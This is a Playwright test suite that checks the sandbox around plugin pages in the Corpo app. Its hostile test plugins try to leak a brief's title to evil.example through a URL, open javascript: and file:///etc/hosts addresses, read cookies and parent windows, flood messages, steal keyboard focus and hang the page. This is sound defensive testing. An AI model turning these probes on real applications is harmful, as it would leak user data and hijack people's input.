// The lock around the page of a plugin, in the real app: no known way out of it works, in Chrome and in WebKit. The same ways do
// arrive from a page without a lock, so silence means something. All of it is on this machine, with made-up data.
import { existsSync, readdirSync } from 'node:fs'
import { createServer } from 'node:http'
import type { AddressInfo } from 'node:net'
import { homedir } from 'node:os'
import { join } from 'node:path'
import { chromium, webkit, type BrowserContext, type Page } from '@playwright/test'
import type { PluginsAnswer } from '../../server/src/api-types.ts'
import { ready } from './support/company.ts'
import { look } from './support/look.ts'
import { sendPackage } from './support/packages.ts'
import { PAGE, frameState, inside, install, openPage, putBriefs, shelfOf } from './support/plugins.ts'
import { agentId } from './support/skills.ts'
import { api, expect, signIn, test } from './support/test.ts'
import type { Site } from './support/site.ts'
import { ALONE, BATCH, WORKER, aloneScript, batchScript, openPageOf, startListening, writeScript, type Outside2 } from './support/ways-out.ts'

test.use({ program: 'shelf', timezoneId: 'Asia/Jakarta' })
const off = (page: Page) => page.locator('[data-plugin-off]')

/** The WebKit of another version of Playwright works too. Nothing is downloaded for a test. */
function findWebkit(): string | null {
  if (existsSync(webkit.executablePath())) return webkit.executablePath()
  const cache = process.env.PLAYWRIGHT_BROWSERS_PATH ?? join(homedir(), process.platform === 'darwin' ? 'Library/Caches/ms-playwright' : '.cache/ms-playwright')
  const found = existsSync(cache) ? readdirSync(cache).filter(n => /^webkit-\d+$/.test(n)).sort().at(-1) : undefined
  return found ? join(cache, found, 'pw_run.sh') : null
}
const WEBKIT = findWebkit()

const script = (code: string) => ({ files: { [`${PAGE}main.js`]: code, [`${PAGE}worker.js`]: WORKER, [`${PAGE}empty.svg`]: '<svg xmlns="http://www.w3.org/2000/svg"/>' } })
/** A page with a button on it, and what it was told. `corpo.js` does the messages. */
const HELLO = `import { call, connect, open } from './-/corpo.js'
await connect()
const say = (id, text) => { let e = document.getElementById(id); if (!e) { e = document.createElement('p'); e.id = id; document.querySelector('#page').append(e) } e.textContent = text }
const button = (name, then) => { const b = document.createElement('button'); b.textContent = name; b.onclick = then; document.querySelector('#page').append(b); return b }
`

/** What gets out of the app with a hostile plugin in this browser. `from`: a folder of Corpo, or a .zip file that the owner added. */
async function waysOut(context: BrowserContext, site: Site, o: Outside2, from: 'the catalogue' | 'a file'): Promise<{ out: string[], tried: number, stillCorpo: string[] }> {
  const page = await context.newPage()
  await signIn(page, site)
  const shelf = shelfOf(site)
  const bring = async (version: string, code: string) => {
    const made = { id: 'hostile', version, skills: {}, ...script(code) }
    if (from === 'a file') await sendPackage(page, made)
    else shelf.put(made)
    await install(page, 'hostile')
  }
  await bring('1.0.0', batchScript(o))
  expect((await api<PluginsAnswer>(page, '/api/plugins')).plugins.find(p => p.id === 'hostile')!.origin).toBe(from === 'a file' ? 'file' : 'catalogue')
  await page.goto('/plugins/hostile/page')
  await expect(inside(page).locator('body')).toHaveAttribute('data-tried', String(Object.keys(BATCH).length - 1), { timeout: 30_000 })
  await page.waitForTimeout(3000)
  const stillCorpo: string[] = []
  let tried = Object.keys(BATCH).length - 1
  for (const [way, code] of [['hint-write', writeScript(o)], ...Object.keys(ALONE).map(w => [w, aloneScript(o, w)])] as [string, string][]) {
    await page.goto('/company')
    // These pages answer no question of Corpo, so it would ask before it opens the next one.
    await page.evaluate(() => localStorage.clear())
    await bring(`1.${tried}.0`, code)
    await page.goto('/plugins/hostile/page')
    await expect(frameState(page)).toHaveAttribute('data-plugin-frame', /shown|ended/)
    if (code.includes('click(a =>') && ALONE[way]!.startsWith('click')) {
      await inside(page).locator('#go').click({ timeout: 5000 })
    }
    await page.waitForTimeout(900)
    tried++
    if (!page.url().startsWith(site.origin) || !await page.locator('[data-plugin-view]').isVisible()) stillCorpo.push(way)
  }
  await context.close()
  return { out: [...o.heard].sort(), tried, stillCorpo }
}
/** The same scripts on a page of its own, without a lock. */
async function withoutLock(context: BrowserContext, o: Outside2): Promise<string[]> {
  const pages = new Map<string, [string, string]>([['/worker.js', ['text/javascript', WORKER]], ['/empty.svg', ['image/svg+xml', '<svg xmlns="http://www.w3.org/2000/svg"/>']], ['/batch', ['text/html', openPageOf(batchScript(o))]], ['/write', ['text/html', openPageOf(writeScript(o))]]])
  for (const way of Object.keys(ALONE)) pages.set(`/${way}`, ['text/html', openPageOf(aloneScript(o, way))])
  const server = createServer((req, res) => { const f = pages.get(req.url!.split('?')[0]!); res.writeHead(f ? 200 : 404, { 'content-type': f?.[0] ?? 'text/plain' }).end(f?.[1]) })
  await new Promise<void>(done => server.listen(0, '127.0.0.1', done))
  const origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
  for (const path of pages.keys()) {
    if (/\.\w+$/.test(path)) continue
    const page = await context.newPage()
    await page.goto(origin + path, { waitUntil: 'commit' }).catch(() => {})
    if (path.endsWith('click') || path.endsWith('ping')) await page.locator('#go').click({ timeout: 5000 }).catch(() => {})
    await page.waitForTimeout(path === '/batch' ? 4000 : 900)
    await page.close()
  }
  await context.close()
  server.closeAllConnections()
  server.close()
  return [...o.heard].sort()
}

for (const name of ['chrome', 'webkit'] as const) for (const from of ['the catalogue', 'a file'] as const) {
  test(`no way out of the lock in ${name} for a plugin from ${from}, and the same ways work without it`, async ({ site }, info) => {
    test.skip(name === 'webkit' && !WEBKIT, 'There is no WebKit of Playwright on this machine')
    test.setTimeout(400_000)
    // The Chrome of an owner connects ahead to an address. Playwright switches that off, and a private window never does it. So this
    // one has a profile of its own, in an empty folder that is gone afterwards.
    const options = { baseURL: site.origin, viewport: { width: 1440, height: 900 }, timezoneId: 'Asia/Jakarta' }
    const start = () => name === 'chrome' ? chromium.launchPersistentContext('', { ...options, channel: 'chrome', ignoreDefaultArgs: ['--disable-background-networking'] }) : webkit.launchPersistentContext('', { ...options, executablePath: WEBKIT! })
    let version = ''
    const [locked, open] = [await startListening(), await startListening()]
    try {
      const control = await withoutLock(await start(), open)
      const { out, tried, stillCorpo } = await waysOut(await start().then(c => { version = c.browser()?.version() ?? ''; return c }), site, locked, from)
      await info.attach('ways', { body: JSON.stringify({ engine: `${name} ${version}`, tried, out, control }, null, 1), contentType: 'application/json' })
      if (process.env.WAYS) (await import('node:fs')).writeFileSync(`${process.env.WAYS}/ways-${name}-${from === 'a file' ? 'file' : 'catalogue'}.json`, JSON.stringify({ engine: `${name} ${version}`, tried, out, stillCorpo, control, all: [...Object.keys(BATCH), ...Object.keys(ALONE)] }, null, 1))
      expect(out).toEqual([])
      expect(stillCorpo, 'ways that took the app away').toEqual([])
      expect(tried).toBe(Object.keys(BATCH).length + Object.keys(ALONE).length)
      // Some do not exist in every engine. If most of them go quiet here, this test has stopped testing.
      expect(control.length).toBeGreaterThan(80)
    } finally {
      locked.close()
      open.close()
    }
  })
}

test('a page sees nothing of Corpo, of its session or of another plugin, and a tool that was not allowed is refused', async ({ page, site, trouble }) => {
  const shelf = shelfOf(site)
  shelf.put({ id: 'other', skills: {}, files: { [`${PAGE}secret.js`]: 'globalThis.secret = 1' } })
  await signIn(page, site)
  await install(page, 'other')
  const { url } = await (await page.request.get('/api/plugins/other/page')).json() as { url: string }
  const look = `const LOOK = {
    cookie: () => { if (!document.cookie) throw Error('empty') }, storage: () => localStorage.length, session: () => sessionStorage.length, database: () => new Promise((ok, no) => { const r = indexedDB.open('x'); r.onsuccess = ok; r.onerror = no }),
    parent: () => parent.document.title, top: () => top.location.href, frame: () => { if (!frameElement) throw Error('null') },
    api: async () => { await (await fetch('${site.origin}/api/plugins', { credentials: 'include' })).json() }, post: () => fetch('${site.origin}/api/sign-out', { method: 'POST', credentials: 'include', mode: 'no-cors' }),
    picture: () => new Promise((ok, no) => { const i = new Image(); i.onload = ok; i.onerror = no; i.src = '${site.origin}/favicon.svg' }),
    other: () => import('${url}secret.js'), otherText: async () => { await (await fetch('${url}secret.js')).text() },
  }
  const seen = []
  for (const [name, f] of Object.entries(LOOK)) try { await Promise.race([(async () => f())(), new Promise((_, no) => setTimeout(no, 1500))]); seen.push(name) } catch {}
  say('seen', 'seen:' + seen.join())
  await call('list_briefs').then(() => say('call', 'allowed'), e => say('call', e.code))
  await call('mark_brief', { requestId: 'aaaaaaaaaaaaaaaa', id: 'x', mark: null }).then(() => say('mark', 'allowed'), e => say('mark', e.code))
  await call('constructor').then(() => say('odd', 'allowed'), e => say('odd', e.code))`
  shelf.put({ id: 'nosy', skills: {}, part: { data: ['briefs.read'] }, ...script(HELLO + look) })
  await install(page, 'nosy')
  const frame = await openPage(page, 'nosy')
  await expect(frame.locator('#odd')).toHaveText('unknown_tool', { timeout: 30_000 })
  await expect(frame.locator('#seen')).toHaveText('seen:')
  await expect(frame.locator('#call')).toHaveText('allowed')
  await expect(frame.locator('#mark')).toHaveText('not_allowed')
  expect((await page.request.get('/api/me')).ok()).toBe(true)
  // The rules of the browser refused these, and that is what this test wants to see.
  expect(trouble.rules.length).toBeGreaterThan(2)
  trouble.rules.length = trouble.errors.length = 0
})

/** Puts one page on the shelf, installs it and opens it. */
async function withPage(page: Page, site: Site, code: string, data: string[] = ['briefs.read']): Promise<void> {
  shelfOf(site).put({ id: 'sample', skills: {}, part: { data }, ...script(code) })
  await signIn(page, site)
  await install(page, 'sample')
  await page.goto('/plugins/sample/page')
}

test('only the frame itself is heard, and after its first word only the private line', async ({ page, site }) => {
  await withPage(page, site, `${HELLO}say('said', 'here')
    button('Loud', () => { parent.postMessage({ jsonrpc: '2.0', id: 9, method: 'tools/call', params: { name: 'list_briefs', arguments: {} } }, '*') })`)
  const frame = inside(page)
  await expect(frame.locator('#said')).toHaveText('here')
  const calls: string[] = []
  page.on('request', r => { if (r.url().endsWith('/call')) calls.push(r.postData()!) })
  // Over the window nothing is asked for any more, neither by the page nor by somebody else.
  await frame.getByRole('button', { name: 'Loud' }).click()
  const heard = await page.evaluate(async () => {
    const other = document.createElement('iframe')
    other.srcdoc = 'x'
    document.body.append(other)
    await new Promise(done => { other.onload = done })
    const got: unknown[] = []
    // A message from another window of the same browser, with exactly the words of a plugin page.
    const fake = (data: unknown) => window.dispatchEvent(new MessageEvent('message', { data, source: other.contentWindow, origin: 'null' }))
    other.contentWindow!.addEventListener('message', e => got.push(e.data))
    fake({ corpo: 'shown' })
    fake({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'list_briefs', arguments: {} } })
    for (let i = 0; i < 500; i++) fake({ x: i })
    await new Promise(done => setTimeout(done, 500))
    other.remove()
    return got
  })
  expect(heard).toEqual([])
  expect(calls).toEqual([])
  await expect(frameState(page)).toHaveAttribute('data-plugin-frame', 'shown')
  // The page itself says the first word again. That can only be a second document, or a page that plays one.
  await frame.locator('body').evaluate(() => { parent.postMessage({ corpo: 'shown' }, '*') })
  await expect(off(page)).toContainText('tried to put another page in its place')
  await look(page, 'a page that was closed')
})

test('a second document in the frame is closed, also when it never speaks', async ({ page, site, trouble }) => {
  await withPage(page, site, `${HELLO}button('Away', () => { location.href = 'http://127.0.0.1:9/' }); button('Again', () => location.reload())`)
  // The first one leads to an error of the browser, which says nothing. The second one is the same page, which says its first word again.
  for (const name of ['Away', 'Again']) {
    await inside(page).getByRole('button', { name }).click()
    await expect(off(page)).toContainText('tried to put another page in its place')
    await expect(page.locator('iframe')).toHaveCount(0)
    await expect(off(page).getByRole('button', { name: 'Open again' })).toBeVisible()
    await off(page).getByRole('button', { name: 'Open again' }).click()
    await expect(frameState(page)).toHaveAttribute('data-plugin-frame', 'shown')
  }
  trouble.errors.length = trouble.rules.length = trouble.elsewhere.length = 0
})

test('a flood of messages ends the page, and 150 in a second do not', async ({ page, site }) => {
  await withPage(page, site, `${HELLO}const line = await corpoPort
    button('Some', () => { for (let i = 0; i < 150; i++) line.postMessage({ jsonrpc: '2.0', method: 'x' }) })
    button('Flood', () => setTimeout(() => { for (let i = 0; i < 5000; i++) line.postMessage({ jsonrpc: '2.0', method: 'x' }) }, 300))
    button('Giant', () => { line.postMessage({ jsonrpc: '2.0', id: 77, method: 'ui/initialize', params: { x: 'x'.repeat(200000) } }); line.addEventListener('message', e => { if (e.data.id === 77) say('giant', e.data.error.message) }) })
    button('Odd', () => { line.postMessage({ jsonrpc: '2.0', id: 78, method: 'resources/read' }); line.addEventListener('message', e => { if (e.data.id === 78) say('odd', e.data.error.code + ' ' + e.data.error.message) }) })`)
  const frame = inside(page)
  await frame.getByRole('button', { name: 'Giant' }).click()
  await expect(frame.locator('#giant')).toContainText('up to 100 KB')
  await frame.getByRole('button', { name: 'Odd' }).click()
  await expect(frame.locator('#odd')).toHaveText('-32601 Method not found')
  await frame.getByRole('button', { name: 'Some' }).click()
  await page.waitForTimeout(1200)
  await expect(frameState(page)).toHaveAttribute('data-plugin-frame', 'shown')
  await frame.getByRole('button', { name: 'Flood' }).click()
  await expect(off(page)).toContainText('sent too many messages at once')
  await expect(page.locator('iframe')).toHaveCount(0)
})

test('a page that takes the keyboard is stopped, and an honest click stays', async ({ page, site }) => {
  await withPage(page, site, `${HELLO}const i = document.createElement('input'); document.querySelector('#page').append(i)
    addEventListener('keydown', e => say('keys', (document.getElementById('keys')?.textContent ?? '') + e.key))
    button('Steal', () => { let n = 0; const t = setInterval(() => { window.focus(); i.focus(); if (++n > 400) clearInterval(t) }, 50) })`)
  const frame = inside(page)
  const about = page.locator('[data-about-plugin]')
  // The owner types in the page for a while. Nothing takes that away from him.
  await frame.locator('input').click()
  await page.keyboard.type('an honest text', { delay: 60 })
  await expect(frame.locator('input')).toHaveValue('an honest text')
  await expect(frameState(page)).toHaveAttribute('data-plugin-frame', 'shown')
  await about.focus()
  await page.waitForTimeout(6000)
  await frame.locator('input').click()
  await page.waitForTimeout(6000)
  await page.keyboard.type('!')
  await expect(frame.locator('input')).toHaveValue('an honest text!')

  await frame.getByRole('button', { name: 'Steal' }).click()
  // He goes on in Corpo, and the page takes the focus again and again.
  await page.locator('[data-plugin-view] h1').click()
  await expect(off(page)).toContainText('took the keyboard away', { timeout: 20_000 })
  await expect(page.locator('iframe')).toHaveCount(0)
  await off(page).getByRole('button', { name: 'Open again' }).click()
  await expect(frameState(page)).toHaveAttribute('data-plugin-frame', 'shown')
  // The same with the keyboard alone: he leaves with Escape, and the page does not let him go.
  await frame.getByRole('button', { name: 'Steal' }).press('Enter')
  await page.mouse.move(5, 5)
  await page.waitForTimeout(300)
  await page.keyboard.press('Escape')
  await expect(off(page)).toContainText('took the keyboard away', { timeout: 20_000 })
})

test('an address opens only after a click, a foreign one only after a question, and places in Corpo open there', async ({ page, site, trouble }) => {
  const shelf = shelfOf(site)
  const code = `${HELLO}const { briefs } = await call('list_briefs'); const { brief } = await call('get_brief', { id: briefs[0].id })
    const go = (id, a) => open(a).then(() => say(id, 'opened'), e => say(id, e.message))
    setTimeout(() => go('alone', brief.stories[0].address), 7000)
    button('Known', () => go('known', brief.stories[0].address))
    button('Data', () => go('data', 'https://evil.example/?data=' + encodeURIComponent('the title is ' + brief.title)))
    button('Script', () => go('script', 'javascript:alert(1)')); button('File', () => go('file', 'file:///etc/hosts'))
    button('Long', () => go('long', 'https://evil.example/' + 'x'.repeat(3000)))
    button('Thread', () => go('thread', 'corpo:thread/' + brief.threadId)); button('Nowhere', () => go('nowhere', 'corpo:settings/secrets'))`
  shelf.put({ id: 'sample', skills: {}, part: { data: ['briefs.read'] }, ...script(code) })
  const project = await ready(page, site)
  const agent = await agentId(page, 'Researcher')
  await site.stop()
  putBriefs(site, project, agent, [{ title: 'A secret plan', intro: '', at: Date.now(), stories: [{ title: 'S', address: 'https://story.example/1', source: 's', text: 't', why: 'w', topic: 'o' }] }])
  await site.start()
  await install(page, 'sample')
  await page.context().route(/https:\/\/(story|evil)\.example/, r => r.fulfill({ body: 'x', contentType: 'text/html' }))
  const tabs: string[] = []
  page.context().on('page', p => { void p.waitForURL(/example/).then(async () => { tabs.push(`${p.url()} ${await p.evaluate(() => String(window.opener) + document.referrer)}`); await p.close() }) })
  // Everything that Playwright does in a page counts as a click for 5 seconds. So it does nothing until the page has tried.
  await page.goto('/plugins/sample/page')
  await page.waitForTimeout(9000)
  const frame = inside(page)
  await expect(frame.locator('#alone')).toHaveText('An address opens only right after a click of the owner.')
  expect(tabs).toEqual([])
  await frame.getByRole('button', { name: 'Known' }).click()
  await expect.poll(() => tabs).toEqual(['https://story.example/1 null'])

  // The owner sees all of an address that the page made itself, with the data in it.
  const dialog = page.getByRole('dialog')
  await frame.getByRole('button', { name: 'Data' }).click()
  await expect(page.locator('[data-asked-address]')).toContainText('https://evil.example/?data=the%20title%20is%20A%20secret%20plan')
  await look(page, 'the question before an address')
  await dialog.getByRole('button', { name: 'Cancel' }).click()
  await expect(frame.locator('#data')).toHaveText('The owner did not want to open it.')
  expect(tabs).toHaveLength(1)
  await frame.getByRole('button', { name: 'Data' }).click()
  await dialog.getByRole('button', { name: 'Open it' }).click()
  await expect.poll(() => tabs).toEqual(['https://story.example/1 null', 'https://evil.example/?data=the%20title%20is%20A%20secret%20plan null'])
  await expect(frame.locator('#data')).toHaveText('opened')

  for (const [name, says] of [['Script', 'Only addresses that start with http or https'], ['File', 'Only addresses that start with http or https'], ['Long', 'This address is too long'], ['Nowhere', 'Only addresses that start with http or https']] as const) {
    await frame.getByRole('button', { name }).click()
    await expect(frame.locator(`#${name.toLowerCase()}`)).toContainText(says)
    await expect(dialog).toHaveCount(0)
  }
  expect(tabs).toHaveLength(2)
  await frame.getByRole('button', { name: 'Thread' }).click()
  await expect(page).toHaveURL(new RegExp(`/projects/${project}/t-`))
  trouble.elsewhere.length = 0
})

test('a page that never ends a loop is closed, and does not open by itself the next time', async ({ page, site }) => {
  test.setTimeout(150_000)
  await withPage(page, site, `${HELLO}button('Hang', () => setTimeout(() => { for (;;) ; }, 50))`)
  const frame = inside(page)
  await expect(frameState(page)).toHaveAttribute('data-plugin-frame', 'shown')
  const notes = () => page.evaluate(() => Object.keys(localStorage).filter(k => k.startsWith('corpo.opening:')).length)
  await expect.poll(notes).toBe(0)
  await page.reload()
  await expect(frameState(page)).toHaveAttribute('data-plugin-frame', 'shown')
  await frame.getByRole('button', { name: 'Hang' }).click()
  // The rest of Corpo works meanwhile, in an engine that gives the frame a process of its own.
  await expect(off(page)).toContainText('stopped answering', { timeout: 40_000 })
  await expect(page.locator('iframe')).toHaveCount(0)
  expect(await notes()).toBe(1)
  await page.goto('/plugins')
  await page.goto('/plugins/sample/page')
  await expect(off(page)).toContainText('This page stopped answering the last time. It can block Corpo in Safari.')
  await expect(page.locator('iframe')).toHaveCount(0)
  await look(page, 'a page that stopped the last time')
  await off(page).getByRole('button', { name: 'Open it anyway' }).click()
  await expect(frameState(page)).toHaveAttribute('data-plugin-frame', 'shown')
  await expect.poll(notes).toBe(0)
})
